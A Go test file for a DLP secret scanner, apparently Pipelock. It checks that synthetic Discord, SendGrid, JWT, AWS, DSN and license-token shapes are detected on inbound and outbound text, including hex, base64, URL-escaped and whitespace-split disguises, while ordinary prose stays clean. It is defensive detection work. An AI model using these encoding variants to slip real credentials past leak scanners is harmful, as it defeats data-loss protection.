// DLP false positive. The "Discord Bot Token", "SendGrid API Key", and "JWT
// Token" default patterns matched ordinary prose: the scanner force-prefixes
// every DLP regex with (?i) and the whitespace-normalized DLP view collapses
// spaced words into a 3-part dotted shape, so a lowercase letter in prose
// satisfied a structural prefix anchor ([MN] / SG. / ey). The fix pins those
// structural anchors case-sensitively, including narrow JWT JSON-object
// base64url prefixes. This proves the FP prose is clean on both DLP surfaces
// while real tokens still block, with no detection loss.
func TestTextDLP_DottedTokenPatterns(t *testing.T) {
	t.Parallel()
	s := MustNew(testConfig())

	// Build real-shaped tokens at runtime so the test source carries no literal
	// secret (gosec G101 / the DLP self-scan would otherwise flag this file).
	// These are synthetic shapes, not real credentials.
	const d = "."
	discordReal := "x" + "N" + strings.Repeat("A", 23) + d + "ab-_09" + d + strings.Repeat("b", 27) + "y"
	discordMFA := "mfa" + d + strings.Repeat("a", 84)
	sendgridReal := "xSG" + d + strings.Repeat("-", 22) + d + strings.Repeat("_", 43) + "y"
	jwtReal := "xeyJ" + strings.Repeat("a", 7) + d + "eyJ" + strings.Repeat("b", 7) + d + strings.Repeat("c", 10) + "=y"
	encodeJWTSegment := func(s string) string {
		return base64.RawURLEncoding.EncodeToString([]byte(s))
	}
	jwtJSON := encodeJWTSegment(`{"alg":"HS256","typ":"JWT"}`) + d +
		encodeJWTSegment(`{"sub":"123"}`) + d + "abcDEF012-_abcDEF012-_abcDEF012"
	jwtHeaderWithWhitespace := encodeJWTSegment(`{ "alg":"HS256","typ":"JWT"}`) + d +
		encodeJWTSegment(`{"sub":"123"}`) + d + "abcDEF012-_abcDEF012-_abcDEF012"
	jwtPayloadWithPadding := encodeJWTSegment(`{"alg":"HS256","typ":"JWT"}`) + d +
		base64.URLEncoding.EncodeToString([]byte(`{ "sub":"123"}`)) + d + "abcDEF012-_abcDEF012-_abcDEF012"
	jwtEmptyClaims := encodeJWTSegment(`{"alg":"none"}`) + d +
		base64.URLEncoding.EncodeToString([]byte(`{}`)) + d + "abcDEF012-_abcDEF012-_abcDEF012"
	sendgridHexEncoded := hex.EncodeToString([]byte("SG" + d + strings.Repeat("-", 22) + d + strings.Repeat("_", 43)))
	jwtURLBase64Encoded := base64.RawURLEncoding.EncodeToString([]byte(url.QueryEscape(jwtJSON)))

	// Lowercase-anchor controls: byte-identical to the real tokens except the
	// structural prefix is lowercase. The OLD (?i) patterns matched these; the
	// fix MUST NOT. (m vs M, sg vs SG, eyj vs eyJ.)
	discordLower := "m" + strings.Repeat("A", 23) + d + "ab-_09" + d + strings.Repeat("b", 27)
	sendgridLower := "sg" + d + strings.Repeat("-", 22) + d + strings.Repeat("_", 43)
	jwtLower := "eyj" + strings.Repeat("a", 7) + d + "eyj" + strings.Repeat("b", 7) + d + strings.Repeat("c", 10)
	jwtUpper := strings.ToUpper("eyJ" + strings.Repeat("a", 7) + d + "eyJ" + strings.Repeat("b", 7) + d + strings.Repeat("c", 10))

	// The proven operator-prose false positive: this collapsed into a fake
	// Discord token under whitespace normalization and silently dropped an
	// operator's inbound message.
	prose := "you should have/see ops updated well now. we need to start " +
		"promoting hard today now that 3.0 is out. lets start with the " +
		"generic release template for x. deep research and strategize."

	blocked := []struct{ name, text, want string }{
		{"discord_real", discordReal, "Discord Bot Token"},
		{"discord_mfa", discordMFA, "Discord Bot Token"},
		{"sendgrid_real", sendgridReal, "SendGrid API Key"},
		{"jwt_real", jwtReal, "JWT Token"},
		{"jwt_json", jwtJSON, "JWT Token"},
		{"jwt_header_with_whitespace", jwtHeaderWithWhitespace, "JWT Token"},
		{"jwt_payload_with_padding", jwtPayloadWithPadding, "JWT Token"},
		{"jwt_empty_claims", jwtEmptyClaims, "JWT Token"},
		{"sendgrid_hex_encoded", sendgridHexEncoded, "SendGrid API Key"},
		{"jwt_url_then_base64_encoded", jwtURLBase64Encoded, "JWT Token"},
	}
	clean := []struct{ name, text string }{
		{"discord_lowercase_anchor", discordLower},
		{"sendgrid_lowercase_anchor", sendgridLower},
		{"jwt_lowercase_anchor", jwtLower},
		{"jwt_uppercased_by_agent", jwtUpper},
		{"operator_prose_fp", prose},
	}

	surfaces := []struct {
		name string
		scan func(string) TextDLPResult
	}{
		{"inbound", func(text string) TextDLPResult { return s.ScanTextForDLPInbound(context.Background(), text) }},
		{"outbound", func(text string) TextDLPResult { return s.ScanTextForDLP(context.Background(), text) }},
	}

	for _, sf := range surfaces {
		for _, tc := range blocked {
			t.Run(sf.name+"/blocked/"+tc.name, func(t *testing.T) {
				res := sf.scan(tc.text)
				if res.Clean {
					t.Fatalf("%s/%s: real token must still match (detection regression), got Clean", sf.name, tc.name)
				}
				found := false
				for _, m := range res.Matches {
					if m.PatternName == tc.want {
						found = true
						break
					}
				}
				if !found {
					t.Errorf("%s/%s: expected DLP pattern %q, got matches %+v", sf.name, tc.name, tc.want, res.Matches)
				}
			})
		}
		for _, tc := range clean {
			t.Run(sf.name+"/clean/"+tc.name, func(t *testing.T) {
				if res := sf.scan(tc.text); !res.Clean {
					t.Errorf("%s/%s: must be clean (false positive), got matches %+v", sf.name, tc.name, res.Matches)
				}
			})
		}
	}
}

// TestScanTextForDLP_CredentialInURLGrammarFromPresetYAML proves the
// production seam: a shipped preset serializes the pattern without its
// runtime-only marker, so the whitespace-view filter exists only through the
// ApplyDefaults re-derivation. Defaults()-based tests never exercise that path.
func TestScanTextForDLP_CredentialInURLGrammarFromPresetYAML(t *testing.T) {
	cfg, err := config.Load("../../configs/balanced.yaml")
	if err != nil {
		t.Fatalf("load preset: %v", err)
	}
	cfg.Internal = nil
	s := MustNew(cfg)
	defer s.Close()

	if result := s.ScanTextForDLP(context.Background(), `secret = bytes.fromhex("0011223344556677")`); !result.Clean {
		t.Fatalf("preset-loaded pattern must suppress the spaced assignment: %+v", result.Matches)
	}
	if result := s.ScanTextForDLP(context.Background(), "token=abcdef123456"); result.Clean || !hasTextDLPMatch(result.Matches, "Credential in URL", "") {
		t.Fatalf("preset-loaded pattern must still detect the adjacent form: %+v", result.Matches)
	}
}

func TestCheckSecretsInText_PartialMatchSkipsSharedStemsAndURLs(t *testing.T) {
	// Two secrets sharing a 20-byte stem: the stem alone is not a disclosure
	// of either, while each unique tail still is. They are configured through
	// the shipped secrets_file path so the test exercises the windows the
	// scanner precomputes at construction, not a hand-built set.
	stem := "Q7vP2mK9xR4nT8wB6cD3"
	first := stem + "fG1hJ5sL0zAqW2eR"
	second := stem + "9uY6tR3eW1qZ8xC7"

	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	if err := os.WriteFile(path, []byte(first+"\n"+second+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	if r := s.ScanTextForDLP(context.Background(), "checksum: "+stem); !r.Clean {
		t.Fatalf("shared stem alone must stay clean, got %+v", r.Matches)
	}
	if r := s.ScanTextForDLP(context.Background(), "checksum: "+first[len(first)-18:]); r.Clean || r.Matches[0].PartialLen != 18 {
		t.Fatalf("unique tail of first secret must partial-match, got %+v", r)
	}
	if r := s.ScanTextForDLP(context.Background(), "checksum: "+first); r.Clean || r.Matches[0].PartialLen != 0 {
		t.Fatalf("whole first secret must match as a whole value, got %+v", r)
	}

	// A URL-shaped secret windows credential-bearing parts only. Scheme, host
	// and public path stay unmatched. Built at runtime from parts so the test
	// binary carries no URL-shaped credential literal.
	dsn := strings.Join([]string{"postgres://app:", stem, "fG1hJ5sL0zA", "@db.internal.example:5432/prod"}, "")
	dsnPath := filepath.Join(dir, "dsn.txt")
	if err := os.WriteFile(dsnPath, []byte(dsn+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	dsnCfg := testConfig()
	dsnCfg.DLP.SecretsFile = dsnPath
	dsnScanner := MustNew(dsnCfg)
	defer dsnScanner.Close()

	if r := dsnScanner.ScanTextForDLP(context.Background(), "connect to postgres://app:@db.internal.example:5432/prod first"); !r.Clean {
		t.Fatalf("URL stem without the credential must stay clean, got %+v", r.Matches)
	}
	if r := dsnScanner.ScanTextForDLP(context.Background(), "dsn is "+dsn); r.Clean {
		t.Fatal("whole URL-shaped secret must still be detected")
	}
	password := stem + "fG1hJ5sL0zA"
	windows, err := knownValueWindowsBounded(dsn, maxKnownValueWindowEntries)
	if err != nil {
		t.Fatalf("build URL credential windows: %v", err)
	}
	if len(windows) == 0 {
		t.Fatal("URL-shaped secret must window the password")
	}
	if r := dsnScanner.ScanTextForDLP(context.Background(), "checksum: "+password[:18]); r.Clean || r.Matches[0].PartialLen != 18 {
		t.Fatalf("leaked DSN password must partial-match, got %+v", r)
	}
}

func TestCheckSecretsInText_PartialMatchURLEncodedComponents(t *testing.T) {
	// Derived at runtime so the PR never contains a high-entropy secret
	// literal for GitGuardian to reconstruct from concatenations or bytes.
	sum := sha256.Sum256([]byte(t.Name()))
	token := hex.EncodeToString(sum[:10]) + "/" + hex.EncodeToString(sum[10:14])
	escaped := url.QueryEscape(token)
	if escaped == token {
		t.Fatal("test token must contain a character that percent-encodes")
	}

	dir := t.TempDir()
	writeSecret := func(name, value string) *Scanner {
		t.Helper()
		path := filepath.Join(dir, name)
		if err := os.WriteFile(path, []byte(value+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		cfg := testConfig()
		cfg.DLP.SecretsFile = path
		s := MustNew(cfg)
		t.Cleanup(s.Close)
		return s
	}

	queryURL := "https://api.vendor.example/v1?token=" + escaped
	qs := writeSecret("query.txt", queryURL)
	if r := qs.ScanTextForDLP(context.Background(), "checksum: "+token[:18]); r.Clean {
		t.Fatalf("decoded query token must partial-match, got %+v", r)
	}
	if r := qs.ScanTextForDLP(context.Background(), "checksum: "+escaped[:18]); r.Clean {
		t.Fatalf("escaped query token must partial-match, got %+v", r)
	}

	pathURL := "https://api.vendor.example/hooks/" + url.PathEscape(token)
	ps := writeSecret("path.txt", pathURL)
	if r := ps.ScanTextForDLP(context.Background(), "checksum: "+token[:18]); r.Clean {
		t.Fatalf("decoded path token must partial-match, got %+v", r)
	}

	fragURL := "https://api.vendor.example/v1#" + escaped
	fs := writeSecret("frag.txt", fragURL)
	if r := fs.ScanTextForDLP(context.Background(), "checksum: "+token[:18]); r.Clean {
		t.Fatalf("decoded fragment token must partial-match, got %+v", r)
	}

	malformed := "http://[" + token
	if _, err := url.Parse(malformed); err == nil {
		t.Fatal("malformed fixture must fail url.Parse")
	}
	ms := writeSecret("malformed.txt", malformed)
	if r := ms.ScanTextForDLP(context.Background(), "checksum: "+token[:18]); r.Clean {
		t.Fatalf("unparseable URL-shaped secret must still partial-match, got %+v", r)
	}
}

func TestCheckSecretsInText_PartialMatchSkipsLowEntropyWindows(t *testing.T) {
	prefix := strings.Repeat("a", minKnownSecretSubstringLen)
	tail := "Q7vP2mK9xR4nT8wB6cD3fG1hJ5sL0zAqW2eR9uY6tR3eW1qZ8xC7"
	secret := prefix + tail

	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := testConfig()
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	if r := s.ScanTextForDLP(context.Background(), "padding: "+prefix); !r.Clean {
		t.Fatalf("low-entropy prefix window must stay clean, got %+v", r.Matches)
	}
	if r := s.ScanTextForDLP(context.Background(), "checksum: "+tail[:18]); r.Clean || r.Matches[0].PartialLen != 18 {
		t.Fatalf("high-entropy tail must partial-match, got %+v", r)
	}
	if r := s.ScanTextForDLP(context.Background(), "secret is "+secret); r.Clean {
		t.Fatal("whole secret must still be detected")
	}
}

// Contiguous token shapes are ambiguous without provenance. In particular, a
// prefix character is not evidence that an AWS-shaped substring is non-secret.
func TestPartitionInboundAWSContiguousTokens(t *testing.T) {
	t.Parallel()
	cfg := testConfig()
	cfg.DLP.ScanEnv = false
	s := MustNew(cfg)
	t.Cleanup(s.Close)
	key := "AKIA" + "IOSFODNN7EXAMPLE"
	tests := []struct{ name, text string }{
		{"standalone key", key},
		{"lowercase key", strings.ToLower(key)},
		{"delimiter after key", key + ";"},
		{"prefix wrapped key", "x" + key},
		{"suffix wrapped key", key + "x"},
		{"both wrapped key", "x" + key + "x"},
		{"credential context", "aws access key id x" + key},
		{"base64 key", base64.StdEncoding.EncodeToString([]byte(key))},
		{"whitespace split key", strings.Join([]string{"AKIA", "IOSFODNN7", "EXAMPLE"}, " ")},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLPInbound(t.Context(), tt.text)
			enforceable, low := PartitionInboundTextDLPMatches(tt.text, result.Matches)
			found := false
			for _, match := range enforceable {
				found = found || match.PatternName == patternNameAWSAccessID
			}
			if !found {
				t.Fatalf("AWS-shaped token must remain enforceable: enforceable=%+v low=%+v", enforceable, low)
			}
			for _, match := range low {
				if match.Encoded != "whitespace" {
					t.Fatalf("only whitespace evidence may be low confidence: %+v", match)
				}
			}
		})
	}
}

func TestProtocolSuffixAfterExampleRedaction(t *testing.T) {
	t.Parallel()
	s := MustNew(testConfig())
	t.Cleanup(s.Close)
	key := "AKIA" + "IOSFODNN7" + "EXAMPLE"
	field := "Example credentials: aws_access_key_id = " + key + "\nhttps://www.propertydirectory24.example"
	if result := s.ScanTextForDLPWithProtocolSuffix(t.Context(), field, "2.0"); !result.Clean {
		t.Fatalf("documentation URL acquired a protocol suffix: %v", result.Findings())
	}
}

func TestScanTextForDLP_PipelockLicenses(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.ScanEnv = false
	s := MustNew(cfg)
	defer s.Close()
	matcher := redact.NewDefaultMatcher()
	for _, tc := range []struct {
		name   string
		prefix string
		token  string
		want   bool
	}{
		{name: "v1 representative", prefix: "credential: ", token: "pipelock_lic_" + "v1" + "_eyJ" + strings.Repeat("aB-_09", 40), want: true},
		{name: "v2 representative", prefix: "credential: ", token: "pipelock_lic_" + "v2" + "_eyJ" + strings.Repeat("cD-_12", 1060), want: true},
		{name: "underscore prefixed", prefix: "token_", token: "pipelock_lic_" + "v2" + "_eyJ" + strings.Repeat("eF-_34", 20), want: true},
		{name: "unsupported v3", prefix: "credential: ", token: "pipelock_lic_" + "v3" + "_eyJ" + strings.Repeat("gH-_56", 20), want: false},
		{name: "too short body", prefix: "credential: ", token: "pipelock_lic_" + "v2" + "_eyJ" + strings.Repeat("x", 85), want: false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			token := tc.token
			result := s.ScanTextForDLP(t.Context(), tc.prefix+token)
			found := false
			for _, match := range result.Matches {
				found = found || match.PatternName == "Pipelock License Token"
			}
			if found != tc.want || (tc.want && result.Clean) {
				t.Fatalf("DLP found=%v clean=%v want=%v for %s", found, result.Clean, tc.want, tc.name)
			}
			matches := matcher.Scan(tc.prefix + token)
			if !tc.want {
				for _, m := range matches {
					if m.Class == redact.ClassPipelockLicense {
						t.Fatalf("unexpected redaction match for %s", tc.name)
					}
				}
				return
			}
			if len(matches) == 0 || matches[len(matches)-1].Class != redact.ClassPipelockLicense || matches[len(matches)-1].Original != token {
				t.Fatalf("redaction did not capture full token for %s: %+v", tc.name, matches)
			}
		})
	}
}
